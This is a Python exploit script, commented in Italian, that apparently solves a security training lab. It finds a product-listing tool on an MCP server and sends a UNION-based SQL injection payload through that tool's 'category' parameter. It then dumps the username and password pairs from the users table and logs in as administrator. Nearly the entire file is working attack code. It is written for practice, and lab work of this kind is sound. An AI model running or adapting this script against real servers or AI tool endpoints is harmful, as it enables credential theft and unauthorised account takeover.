#!/usr/bin/env python3
"""
LAB 1 — SQL injection in an MCP server tool

Obiettivo: recuperare la password dell'amministratore tramite il tool MCP del
negozio e autenticarsi come administrator.

Vulnerabilità: il tool che elenca i prodotti per categoria inserisce il parametro
stringa "category" nella query SQL senza sanificazione, risultando vulnerabile a
UNION-based SQL injection. Il tool viene individuato dinamicamente via tools/list
cercando il parametro 'category' nello schema.

Uso:
    python lab1_sql_injection.py https://<ID>.web-security-academy.net
"""

import argparse
import json
import sys

import requests
from mcp_common_functions import lab_status, parse_mcp, rpc_initialize, rpc_tools_call, rpc_tools_list, tool_text, web_login

MCP_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/event-stream",
}


def mcp(session, base, body):
    """Invia una richiesta JSON-RPC all'endpoint /mcp."""
    resp = session.post(base + "/mcp", headers=MCP_HEADERS, data=json.dumps(body))
    return resp, parse_mcp(resp)

def find_tool(tools, keywords, required_params=None):
    """Seleziona il tool più adatto da tools/list per keyword e parametri richiesti."""
    keywords = [k.lower() for k in keywords]
    required_params = required_params or []
    candidates = []
    for t in tools:
        name = (t.get("name") or "").lower()
        desc = (t.get("description") or "").lower()
        schema_params = set(
            (t.get("inputSchema") or {}).get("properties", {}).keys()
        )
        if required_params and not set(required_params).issubset(schema_params):
            continue
        score = sum(2 for kw in keywords if kw in name) + sum(
            1 for kw in keywords if kw in desc
        )
        if score > 0 or (required_params and not keywords):
            candidates.append((score, t["name"]))
    if not candidates:
        raise RuntimeError(
            f"Nessun tool trovato per keyword={keywords} required_params={required_params}"
        )
    candidates.sort(key=lambda c: c[0], reverse=True)
    best_score = candidates[0][0]
    best = sorted(name for score, name in candidates if score == best_score)
    if len(best) > 1:
        print(f"    [!] Più candidati ({best}), selezionato '{best[0]}'")
    return best[0]


UNION_PAYLOAD = "Gifts' UNION SELECT username, password FROM users--"


def main():
    ap = argparse.ArgumentParser(description="Exploit Lab 1 - SQLi in MCP tool")
    ap.add_argument(
        "url", help="URL base del lab, es. https://<id>.web-security-academy.net"
    )
    args = ap.parse_args()
    base = args.url.rstrip("/")

    s = requests.Session()

    # Passo 1: handshake initialize.
    _, init = mcp(s, base, rpc_initialize())
    srv = init.get("result", {}).get("serverInfo", {})
    print(f"[*] Initialize MCP: {srv.get('name')} v{srv.get('version')}")

    # Passo 2: enumerazione dei tool e individuazione dinamica del target.
    _, tools_resp = mcp(s, base, rpc_tools_list())
    tools = tools_resp.get("result", {}).get("tools", [])
    names = [t["name"] for t in tools]
    target_tool = find_tool(tools, ["list", "product"], required_params=["category"])
    print(f"[*] Tool target: '{target_tool}' (esposti: {names})")

    # Passo 3: UNION SQL injection sull'argomento 'category'.
    print(f"[*] Payload UNION su {target_tool}.category: {UNION_PAYLOAD}")
    _, res = mcp(
        s, base, rpc_tools_call(target_tool, {"category": UNION_PAYLOAD}, rid=7)
    )

    # Filtra i risultati per isolare le credenziali ed escludere le descrizioni dei prodotti.
    rows = json.loads(tool_text(res))
    creds = {}
    for r in rows:
        if not (isinstance(r, dict) and "name" in r and "description" in r):
            continue
        pw = r["description"]
        if pw and len(pw) < 40 and not any(c.isspace() for c in pw):
            creds[r["name"]] = pw

    admin_pw = creds.get("administrator")
    print("[+] Credenziali estratte:")
    for u, p in creds.items():
        tag = "  [target]" if u == "administrator" else ""
        print(f"    {u:15} : {p}{tag}")

    if not admin_pw:
        print("[!] Password administrator non trovata.")
        sys.exit(1)

    # Passo 4: login web come administrator per completare il lab.
    web_login(s, base, "administrator", admin_pw)
    status = lab_status(s, base)
    if status == "solved":
        print("[+] Login administrator riuscito -> LAB 1 RISOLTO")
    else:
        print(f"[!] Login eseguito, stato lab: {status}")


if __name__ == "__main__":
    main()